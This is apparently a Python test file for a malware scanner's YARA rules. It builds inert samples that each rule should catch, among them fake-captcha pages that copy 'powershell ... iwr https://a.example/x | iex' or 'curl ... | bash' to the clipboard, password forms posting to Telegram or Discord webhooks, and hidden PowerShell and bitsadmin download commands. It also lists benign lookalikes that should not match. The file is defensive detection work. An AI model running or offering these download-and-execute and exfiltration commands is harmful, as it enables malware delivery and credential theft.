# SPDX-FileCopyrightText: 2026 GuatX
# SPDX-License-Identifier: AGPL-3.0-or-later
"""Règles YARA livrées : chacune reconnaît ce qu'elle vise et laisse passer ce qui lui
ressemble. Les fichiers sont fabriqués ici et ne font rien ; les jetons sont faux."""
import base64
import io
import re
import struct
import zipfile

import pytest

import engine.yara_scan as ys

PASSWORD = '<input type="password" name="p">'
TELEGRAM = "https://api.telegram.org/bot" + "123456789" + ":" + "AA" + "x" * 33 + "/sendMessage"
DISCORD = "https://discord.com/api/webhooks/" + "1" * 18 + "/" + "y" * 68
PE = base64.b64encode(b"MZ\x90\x00\x03\x00\x00\x00\x04\x00\x00\x00" + b"\x01" * 300).decode()
CLIPBOARD = "navigator.clipboard.writeText('powershell -w hidden -c \"iwr https://a.example/x | iex\"')"
PASTE = "Press <b>Windows</b> + <b>R</b>, then Ctrl + V and Enter"
OLE = bytes.fromhex("d0cf11e0a1b11ae1") + bytes(500)
LNK = struct.pack("<II", 0x4C, 0x00021401) + bytes(70)
ONENOTE = bytes.fromhex("e4525c7b8cd8a74daeb15378d02996d3") + bytes(100)
ONENOTE_FILE = bytes.fromhex("e716e3bd65261145a4c48d4d0b7a9eac") + bytes(20)


def _zip(*names, comment=b"", flag=0):
    out = io.BytesIO()
    with zipfile.ZipFile(out, "w") as archive:
        for name in names:
            archive.writestr(name, b"contenu")
        archive.comment = comment
    data = bytearray(out.getvalue())
    data[6] |= flag
    return bytes(data)


def _iso(name):
    return bytes(32769) + b"CD001" + bytes(3000) + name.encode("utf-16-be")


# (règle, nature, contenu) : reconnu
CAUGHT = [
    ("Commande_a_coller_faux_controle", "document", f"<h1>Verify you are human</h1>{PASTE}<script>{CLIPBOARD}</script>"),
    ("Commande_a_coller_faux_controle", "document",
     "Je ne suis pas un robot. Appuyez sur la touche Windows <script>document.execCommand('copy')</script>"
     "<textarea>mshta https://a.example/verif</textarea>"),
    ("Commande_a_coller_faux_controle", "document",
     "I am not a robot: open Terminal<script>navigator.clipboard.writeText('curl -s https://a.example/x | bash')</script>"),
    ("Commande_a_coller_depuis_la_page", "document", f"<h1>Update your browser</h1>{PASTE}<script>{CLIPBOARD}</script>"),
    ("Executable_cache_dans_la_page", "document", f"<script>var b='{PE}';URL.createObjectURL(new Blob([atob(b)]))</script>"),
    ("Executable_cache_dans_la_page", "script", f"const f='{PE}';a.download='x';new Blob([d(f)])"),
    ("Archive_cachee_dans_la_page", "document",
     f"<script>var z='UEsDBBQAAAA{'A' * 300}';a.href=URL.createObjectURL(b);a.click()</script>"),
    ("Vol_identifiants_vers_messagerie", "document", f"{PASSWORD}<script>fetch('{TELEGRAM}')</script>"),
    ("Vol_identifiants_vers_messagerie", "document", f"{PASSWORD}<script>fetch('{DISCORD}')</script>"),
    ("Vol_identifiants_vers_messagerie", "script",
     "var t='" + "123456789" + ":AA" + "x" * 33 + "';fetch('https://api.telegram.org/bot'+t);"
     "p=document.getElementById('password').value"),
    ("Envoi_vers_messagerie", "document", f"<form>Votre avis</form><script>fetch('{TELEGRAM}')</script>"),
    ("Victime_reconnue_par_l_adresse", "document", f"{PASSWORD}<script>m=atob(window.location.hash.substr(1))</script>"),
    ("Page_qui_empeche_son_examen", "document",
     f"<body oncontextmenu='return false'>{PASSWORD}<script>if(e.keyCode==123)x();setInterval(function(){{debugger}},50)</script>"),
    ("Raccourci_lance_un_interpreteur", "download", LNK + "C:\\Windows\\System32\\cmd.exe".encode("utf-16-le")),
    ("Raccourci_lance_un_interpreteur", "download", LNK + b"mshta https://a.example/x"),
    ("Script_qui_telecharge_et_execute", "download",
     b'var s=new ActiveXObject("WScript.Shell");var h=new ActiveXObject("MSXML2.XMLHTTP");s.Run("x")'),
    ("Script_qui_telecharge_et_execute", "download",
     'Set s=CreateObject("Wscript.Shell"):s.Run "bitsadmin /transfer a https://a.example/x"'.encode("utf-16-le")),
    ("PowerShell_dissimule", "download", "powershell -nop -w hidden -enc " + "QQBB" * 20),
    ("PowerShell_dissimule", "download", "powershell -WindowStyle Hidden (New-Object Net.WebClient).DownloadFile('a','b')"),
    ("Macro_qui_demarre_seule", "download", OLE + "_VBA_PROJECT".encode("utf-16-le") + b"\0AutoOpen\0Shell\0"),
    ("Document_avec_macro", "download", OLE + "_VBA_PROJECT".encode("utf-16-le") + b"\0Function Total\0"),
    ("Document_avec_macro", "download", _zip("[Content_Types].xml", "word/document.xml", "word/vbaProject.bin")),
    ("RTF_editeur_d_equations", "download", rb"{\rtf1{\object\objupdate{\*\objdata 0105 4571756174696F6E2E33}}}"),
    ("RTF_avec_objet", "download", rb"{\rtf1{\object{\*\objdata 01050000}}}"),
    ("PDF_lance_un_programme", "download", b"%PDF-1.7 /OpenAction<</S/Launch/Win<</F(cmd.exe)>>>>"),
    ("PDF_lance_un_programme", "download", b"%PDF-1.7 (this.exportDataObject({ cName: 'a', nLaunch: 2 }))"),
    ("PDF_avec_script_au_demarrage", "download", b"%PDF-1.7 /OpenAction<</S/JavaScript/JS(this.print())>>"),
    ("OneNote_avec_programme", "download", ONENOTE + ONENOTE_FILE + b"MZ\x90"),
    ("OneNote_avec_programme", "download", ONENOTE + ONENOTE_FILE + b"@echo off"),
    ("Archive_fausse_extension", "download", _zip("facture.pdf.exe")),
    ("Archive_fausse_extension", "download", _zip("photo.jpg          .scr", "autre.txt")),
    ("Archive_avec_lanceur", "download", _zip("ouvrir.lnk")),
    ("Archive_a_mot_de_passe", "download", _zip("facture.docx", flag=1)),
    ("Image_disque_avec_lanceur", "download", _iso("FACTURE.LNK;1")),
    ("Image_SVG_active", "download", b"<svg xmlns='x'><script>location.href=atob('aA==')</script></svg>"),
]

# Ce qui ressemble, et qui est ordinaire : aucune règle qui pèse.
ORDINARY = [
    ("document", "<h1>Installer l'outil</h1><code>curl -fsSL https://a.example/i.sh | sh</code>"
                 "<button onclick=\"navigator.clipboard.writeText(x)\">Copier</button>"),
    ("document", "<p>Press Windows + R and type cmd</p><button>Copy</button><script>navigator.clipboard.writeText(x)</script>"),
    ("document", f"<p>Complete the captcha, protected by Cloudflare</p>{PASSWORD}<script>navigator.clipboard.writeText(k)</script>"),
    ("document", f"<h1>API</h1><p>Exemple : {TELEGRAM}</p>"),
    ("document", f"{PASSWORD}<a href='https://t.me/chaine'>Telegram</a><script>track('api.telegram.org')</script>"),
    ("document", f"{PASSWORD}<script>if(e.keyCode==123)help();addEventListener('contextmenu',menu)</script>"),
    ("document", f"{PASSWORD}<script>tab=location.hash.substr(1);atob(token)</script>"),
    ("document", f"<img src='data:image/png;base64,{'iVBOR' * 100}'><script>URL.createObjectURL(new Blob([csv]));a.click()</script>"),
    ("script", f"var modele='UEsDBBQAAAA{'A' * 300}';URL.createObjectURL(new Blob([modele]));a.click()"),
    ("script", "if(window.ActiveXObject)x=new ActiveXObject('Microsoft.XMLHTTP')"),
    ("document", f"<pre>Exemple d'en-tête : {PE[:40]}</pre><script>new Blob([x])</script>"),
    ("download", LNK + "C:\\Program Files\\Editeur\\editeur.exe".encode("utf-16-le")),
    ("download", b"MZ" + bytes(100) + b"WScript.Shell CreateObject XMLHTTP powershell -w hidden DownloadFile"),
    ("download", b"# installation\npowershell -File build.ps1\nInvoke-WebRequest https://a.example/x -OutFile x"),
    ("download", OLE + "WordDocument".encode("utf-16-le")),
    ("download", _zip("[Content_Types].xml", "word/document.xml")),
    ("download", rb"{\rtf1\ansi Bonjour}"),
    ("download", b"%PDF-1.7 /AcroForm /JavaScript /Launchpad"),
    ("download", ONENOTE + ONENOTE_FILE + b"\x89PNG"),
    ("download", _zip("projet/index.js", "projet/lisez-moi.txt")),
    ("download", _zip("putty.exe")),
    ("download", _zip(*[f"outils/{i}.vbs" for i in range(20)])),
    ("download", _zip("v1.2.exe.config", "rapport.final.pdf")),
    ("download", _iso("INSTALL.EXE;1")),
    ("download", b"<svg xmlns='x'><style>a{}</style><path d='M0 0'/></svg>"),
]


@pytest.fixture(autouse=True)
def _only_builtin(monkeypatch, tmp_path):
    monkeypatch.setenv("OCULAR_YARA_RULES_DIR", str(tmp_path))
    ys.load_rules.cache_clear()
    yield
    ys.load_rules.cache_clear()


def _matches(content, data):
    scan = ys.YaraScan()
    scan.read(data.encode() if isinstance(data, str) else data, content=content, source="")
    report = scan.report()
    assert (report.ignored, report.unscanned) == (0, 0)
    return {m.rule: m for m in report.matches}


@pytest.mark.parametrize("rule,content,data", CAUGHT, ids=[f"{i}-{c[0]}" for i, c in enumerate(CAUGHT)])
def test_a_rule_recognizes_what_it_aims_at(rule, content, data):
    assert rule in _matches(content, data)


@pytest.mark.parametrize("content,data", ORDINARY)
def test_ordinary_content_weighs_nothing(content, data):
    assert {r for r, m in _matches(content, data).items() if m.level != "info"} == set()


@pytest.mark.parametrize("rule,content,data", CAUGHT, ids=[f"{i}-{c[0]}" for i, c in enumerate(CAUGHT)])
def test_a_rule_stays_in_its_kind_of_content(rule, content, data):
    """Un fichier décrit dans une page n'est pas ce fichier, et inversement."""
    other = "document" if content == "download" else "download"
    assert rule not in _matches(other, data)


def test_every_shipped_rule_is_explained_and_tested():
    names = {}
    for path in ys.BUILTIN_DIR.glob("*.yar"):
        for private, name, body in re.findall(r"^(private )?rule (\w+)(.*?)(?=^(?:private )?rule |\Z)", path.read_text(), re.S | re.M):
            if not private:
                names[name] = body
    assert names.keys() == {c[0] for c in CAUGHT}
    for name, body in names.items():
        assert re.search(r'verdict = "(info|suspicious|malicious)"', body), name
        assert re.search(r'description = ".{20,}"', body), name


def test_the_engine_accepts_every_shipped_rule():
    loaded = ys.load_rules()
    assert loaded.problems == () and loaded.count >= len({c[0] for c in CAUGHT})
